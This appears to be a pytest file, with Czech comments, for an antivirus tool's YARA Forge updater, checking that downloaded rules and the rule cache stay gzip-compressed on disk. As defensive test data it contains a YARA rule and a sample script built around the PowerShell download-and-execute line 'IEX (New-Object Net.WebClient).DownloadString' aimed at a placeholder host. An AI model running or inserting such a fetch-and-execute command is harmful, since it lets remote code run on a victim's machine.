"""Verze 2.0.7: pravidla YARA Forge a mezipaměť YARA jen komprimované (Defender je hlásil jako trojana)."""

from __future__ import annotations

import gzip
import io
import zipfile

import pytest

RULE = b"""/*
 * Creation Date: 2026-12-13
 * Number of Rules: 1
 */
rule TEST_Forge_Payload { meta: score = 90 strings: $a = "IEX (New-Object Net.WebClient).DownloadString" condition: $a }
"""


@pytest.fixture()
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "home"))
    return tmp_path / "home"


def _zip(data: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("packages/core/yara-rules-core.yar", data)
    return buf.getvalue()


def _plain_on_disk(folder) -> list:
    return [f for f in folder.rglob("*") if f.is_file() and b"DownloadString" in f.read_bytes()]


def test_forge_rules_never_stored_as_plain_text(home):
    from antivir import yara_forge

    seen = []
    info = yara_forge.update(opener=lambda req, timeout=None: io.BytesIO(_zip(RULE)), validate=seen.append)
    assert info == {"date": "2026-12-13", "rules": 1}
    assert seen and "DownloadString" in seen[0]          # ověřuje se text v paměti
    assert yara_forge.RULE_FILE.endswith(".gz")
    assert not _plain_on_disk(home)                      # na disku žádný čitelný škodlivý kód
    assert yara_forge.read_rules(yara_forge.forge_dir() / yara_forge.RULE_FILE) == RULE


def test_old_plain_forge_file_is_converted(home):
    from antivir import yara_forge

    folder = home / "rules_forge"
    folder.mkdir(parents=True)
    (folder / yara_forge.OLD_RULE_FILE).write_bytes(RULE)
    assert yara_forge.forge_dir() == folder
    assert not (folder / yara_forge.OLD_RULE_FILE).exists()
    assert gzip.decompress((folder / yara_forge.RULE_FILE).read_bytes()) == RULE
    assert yara_forge.info() == {"date": "2026-12-13", "rules": 1}
    assert not _plain_on_disk(home)


def test_engine_loads_compressed_rules_and_cache(home, tmp_path):
    pytest.importorskip("yara")
    from antivir import yara_forge
    from antivir.yara_engine import YaraEngine

    yara_forge.update(opener=lambda req, timeout=None: io.BytesIO(_zip(RULE)))
    cache = home / "cache" / "yara_rules.yarc"
    sample = tmp_path / "x.ps1"
    sample.write_bytes(b"IEX (New-Object Net.WebClient).DownloadString('http://x')")
    for _ in range(2):  # podruhé z mezipaměti
        engine = YaraEngine([yara_forge.forge_dir()], cache, background=False)
        assert engine.error is None and engine.rules is not None
        assert [m.rule for m in engine.rules.match(str(sample))] == ["TEST_Forge_Payload"]
    assert cache.read_bytes()[:2] == b"\x1f\x8b"         # mezipaměť je komprimovaná
    assert not _plain_on_disk(home)


def test_missing_forge_rules_trigger_download(home):
    from antivir import yara_forge

    assert not yara_forge.installed()  # např. soubor smazal antivirus
    yara_forge.update(opener=lambda req, timeout=None: io.BytesIO(_zip(RULE)), validate=lambda t: None)
    assert yara_forge.installed()
